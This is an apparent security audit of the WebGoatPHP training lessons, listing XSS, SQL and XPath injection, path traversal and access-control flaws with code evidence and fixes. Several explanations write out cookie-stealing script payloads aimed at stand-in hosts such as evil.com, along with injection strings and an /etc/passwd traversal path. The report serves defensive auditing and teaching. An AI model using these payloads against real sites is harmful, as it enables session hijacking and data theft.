
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` are attacker-controlled values interpolated directly into HTML without `htmlspecialchars()` or any output encoding. A request such as `user=<img src=x onerror=alert(document.cookie)>&resource=x` causes the payload to be embedded in the rendered page (`$this->htmlContent`), executing arbitrary JavaScript in the victim's browser (session theft, CSRF-style actions). Note that even if the user lookup fails, `$userId` becomes `-1` but the raw `$_POST['user']` string is still reflected, so the injection works regardless of whether the user exists.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on Delete action (broken access control)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-805 / CWE-285 (improper authorization; business-layer function protected only by UI)
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {
        ...
        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The "Delete" button is only rendered for admins (screen 2), but the handler never verifies the logged-in user's role server-side. Any authenticated user (e.g., an employee) can POST `action=Delete&user=<id>` and delete arbitrary users. This is the core flaw the lesson demonstrates, and it is genuinely present in the code.

### [HIGH] IDOR — any user can view any user's sensitive data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89, 202-244`
- **CWE**: CWE-639 (Authorization Bypass on User ID)
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
```
- **Explanation**: `showScreen3()` uses the attacker-supplied `$_POST['user']` with no check that it matches the session user or that the user is authorized. Any logged-in employee can POST `action=View&user=7` to retrieve another user's salary, credit card number, and card limit.

### [LOW] Plaintext password storage and comparison
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265`
- **CWE**: CWE-256 (Unprotected Storage of Credentials)
- **Evidence**:
```
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
```
- **Explanation**: Passwords are stored in cleartext in the database (see `reset()`, lines 305-322) and compared directly. A database leak exposes all credentials; no hashing (e.g., `password_hash`) is used.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication bypass via exception handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:78-91`
- **CWE**: CWE-288 (Authentication Bypass Using Alternate Path) / CWE-755 (Improper Handling of Exceptional Conditions)
- **Evidence**:
```
try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session data (`login`) is saved with the attacker-supplied username at line 76 *before* credentials are validated. If credential validation throws an exception (e.g., by omitting the `password` parameter, causing an undefined-index/error, or otherwise forcing an error), the catch block swallows the exception and never deletes the session. Execution then reaches line 99, where `getSessionData(self::SESSION_NAME)` returns the attacker-set username and the user is treated as authenticated — a complete authentication bypass without knowing the password.

### [MEDIUM] Reflected/stored XSS via unescaped username in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: `$username` originates directly from `$_POST['username']` (line 76) and is stored in session data, then echoed into the HTML response without `htmlspecialchars()` or any output encoding. An attacker submits a username such as `<script>document.location='//evil.com/?c='+document.cookie</script>`; on any subsequent request where the session is considered logged in, the payload executes in the victim's browser, enabling session hijacking or defacement.

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Forced browsing — unauthenticated access to protected configuration page
- **File**: `challenges/single/ForcedBrowsing/index.php:64`
- **CWE**: CWE-425 (Direct Request / Forced Browsing)
- **Evidence**:
```
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: Access to the "configuration page" is granted solely based on the user-supplied request path (`$_REQUEST['__r']`) matching `/conf`, with no authentication, authorization, or session check of any kind. Any unauthenticated user who guesses or enumerates the URL (e.g., appending `/conf`) reaches a page that exposes administrative functionality ("reset the admin password"). This is the classic forced-browsing flaw: security by obscurity of the URL rather than server-side access control. Note: this is an intentionally vulnerable WebGoat-style lesson demonstrating this exact weakness; if deployed outside a sandboxed training environment, it constitutes a real broken-access-control issue.

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Reflected XSS via unsanitized POST value in HTML output
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: The `username` POST parameter is interpolated directly into HTML without `htmlspecialchars()` or any output encoding. An attacker can submit `username` containing `<script>document.location='https://evil.com/?c='+document.cookie</script>` (e.g., via a crafted auto-submitting form or CSRF link), causing arbitrary JavaScript to execute in the victim's browser session when the page renders the "Dear <input>..." message. Impact: session hijacking, credential theft, or defacement within the WebGoatPHP application context.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Sensitive cookie set without HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: A cookie named `unique2u` carrying a session-identifier-like value (`SESSION-123456678`) is set with the HttpOnly flag explicitly disabled. Any XSS on the page (the lesson's own category is XSS) allows an attacker to read the cookie via `document.cookie` and steal the session token. The default path also omits the `Secure` flag, so the cookie is transmitted over plain HTTP.

### [LOW] Client-controlled lesson completion (broken access control)
- **File**: `challenges/single/HTTPOnly/index.php:81-83`
- **CWE**: CWE-807
- **Evidence**:
```
if (isset($_POST['success'])) {
     $this->setCompleted(true);
}
```
- **Explanation**: Lesson completion is granted based solely on an attacker-supplied POST parameter with no server-side verification that the lesson objective was actually achieved. Anyone can mark the lesson complete by sending `POST success=1`, defeating the challenge's access-control logic.

## challenges/single/HiddenFields/index.php

### [HIGH] Price tampering via client-controlled hidden field
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-471 (Reliance on Data Without Validation) / CWE-807 (Reliance on Untrusted Inputs in a Security Decision)
- **Evidence**:
```
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The server trusts the `price` (and `quantity`) values submitted by the client, which are transmitted via hidden HTML form fields. An attacker can intercept the request (e.g., with a proxy) and set `price` to an arbitrary value such as `1`, causing the item to be purchased at a fraction of its real cost. The server-side "check" (`$_POST['price'] < 3000`) is meaningless because the attacker fully controls that value. The price must be validated server-side against a trusted source (e.g., a server-side product catalog), never taken from the client.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unsanitized user input echoed into HTML
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is URL-decoded and then concatenated directly into the HTML response without any output encoding (`htmlspecialchars`) or input sanitization. An attacker can submit `username=<script>document.location='https://evil.com/?c='+document.cookie</script>` (or an `<img src=x onerror=...>` payload) and the injected script executes in the browser of any user who views the rendered lesson page, enabling session hijacking, credential theft, or defacement. The `str_replace` only converts newlines to `<br>` and does not escape HTML metacharacters.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated user input
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `$_POST['station']` (line 106) is passed unvalidated into `getWeatherInfo()` and concatenated directly into the SQL query. An attacker can submit e.g. `101 OR 1=1` (or use UNION/stacked payloads depending on the `\jf::SQL` wrapper) to read arbitrary rows or data from the database. Even though this is an intentionally vulnerable lesson, the injection is real and exploitable by any user with access to the lesson page.

### [MEDIUM] Reflected XSS via unescaped POST value
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: `$_POST['station']` is echoed into the HTML response without `htmlspecialchars()` or any encoding. A request with `station=<script>document.location='//evil/?c='+document.cookie</script>` (or an event handler payload) results in attacker-controlled JavaScript executing in the victim's browser, enabling session hijacking or defacement via a crafted POST (e.g., auto-submitted cross-site form).

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal in file read via POST parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` POST parameter is concatenated directly to the allowed directory with no canonicalization or allowlist check. An attacker can submit `file=../../../../etc/passwd` (or any absolute path like `/etc/passwd`, since `$allowedDir."/etc/passwd"` with `..` sequences or even `file=../../index.php` resolves outside the directory) to read arbitrary files readable by the web server user, including application source code, configuration files, and secrets.

### [MEDIUM] Reflected XSS via unsanitized file name output
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The attacker-controlled `$_POST['file']` value is echoed into the HTML response without `htmlspecialchars()` encoding. A crafted POST such as `file=<script>document.location='//evil/?c='+document.cookie</script>` (with `file_exists` satisfied via a traversal path to a real file) executes attacker JavaScript in the victim's browser session, enabling session hijacking or CSRF against the application.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored XSS via unsanitized email content echoed to page
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
...
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: User-supplied `$_POST['content']` is stored in the session and later concatenated directly into the HTML response without any escaping (no `htmlspecialchars`). An attacker submits content containing `<script>...</script>` (which trivially passes the `strpos($_POST['content'], "?SID=")` check by appending `?SID=x`), causing arbitrary JavaScript execution in the victim's browser when stage 2 is rendered — session hijacking, cookie theft, or defacement.

### [LOW] Hardcoded credentials
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Valid login credentials are hardcoded in source and even disclosed in the hints (line 67), allowing anyone to bypass the lesson's login stage. In a real application this pattern would constitute hardcoded authentication secrets; here it is a deliberate lesson element, hence LOW.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Weak authentication cookie using trivially reversible encoding
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131-138`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-327
- **Evidence**:
```
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
- **Explanation**: The authentication cookie is just the username concatenated with a hardcoded salt (`"12345"`), then "encoded" with a Caesar shift of +1 and a string reversal — both trivially reversible without any secret. An attacker who knows or guesses a username (e.g., `alice`, hardcoded at line 34) can forge a valid cookie offline: compute `strrev(shift+1("alice12345"))` and set `AuthCookie` to that value, gaining authenticated access as any user without knowing the password. The hardcoded salt (line 35) provides no security since it is in source and the transformation is not a keyed hash. Cookies should be cryptographically random session tokens or HMACs with a server-side secret.

### [LOW] Hardcoded credentials in source code
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
- **Explanation**: Valid usernames, passwords (equal to usernames, lines 71/74), and the cookie salt are hardcoded in source. Anyone with access to the codebase (or the deployed source) can log in directly or forge authentication cookies.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in login query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied `$_POST['username']` and `$_POST['pass']` are concatenated directly into an XPath expression without sanitization or parameterization. An attacker can submit a username like `' or '1'='1` (or `' or 1=1 or 'a'='a`) to break out of the predicate and match all employee nodes, bypassing authentication entirely. This leaks all employee records (loginID, account number, salary) via the output loop at lines 81–88, and since the lesson marks completion when `count($employees) > 1`, it also defeats the access check. Even outside the lesson context, this is a genuine authentication bypass and data disclosure. The correct fix is to use `xpath()` with bound parameters via `XPathEvaluator`/`DOMXPath::query` with `sprintf`-escaped values, or better, an XPath query builder that parameterizes values.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unescaped user input in error message
- **File**: `challenges/single/XSS1/index.php:71-72`
- **CWE**: CWE-79
- **Evidence**:
```
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` is interpolated directly into HTML output without `htmlspecialchars()` or any output encoding. An attacker who submits a non-numeric pin such as `<script>document.location='https://evil.example/?c='+document.cookie</script>` gets arbitrary JavaScript executed in the browser of anyone viewing the reflected response (e.g., via a crafted form/link), enabling cookie theft, session hijacking, or defacement.

## challenges/single/XSS2/index.php

### [HIGH] Stored XSS via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<li>$message[message]</li>";
```
- **Explanation**: User-supplied `$_POST['message']` (line 65) is stored in the database without sanitization and later echoed directly into the HTML page without `htmlspecialchars()` or any output encoding. An attacker can submit a message such as `<script>document.location='http://evil.com/?c='+document.cookie</script>`, which is then executed in the browser of every user who views the lesson page, enabling session hijacking, cookie theft, and defacement. This is a persistent/stored XSS since the payload remains in the database until messages are deleted.

## challenges/single/XSS3/index.php

### [HIGH] Cross-Site Scripting via unsanitized user-supplied message
- **File**: `challenges/single/XSS3/index.php:61-63`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The user-controlled `$_POST['message']` is passed to `addMessage()` without any sanitization or output encoding. The message is stored and later rendered into the lesson's HTML page, allowing an attacker to inject arbitrary JavaScript (e.g., `<script>document.location='http://evil/?c='+document.cookie</script>`), resulting in stored XSS, session hijacking, or defacement of the page for any user viewing the lesson. The input should be escaped with `htmlspecialchars()` (with `ENT_QUOTES`) on output, or validated on input.
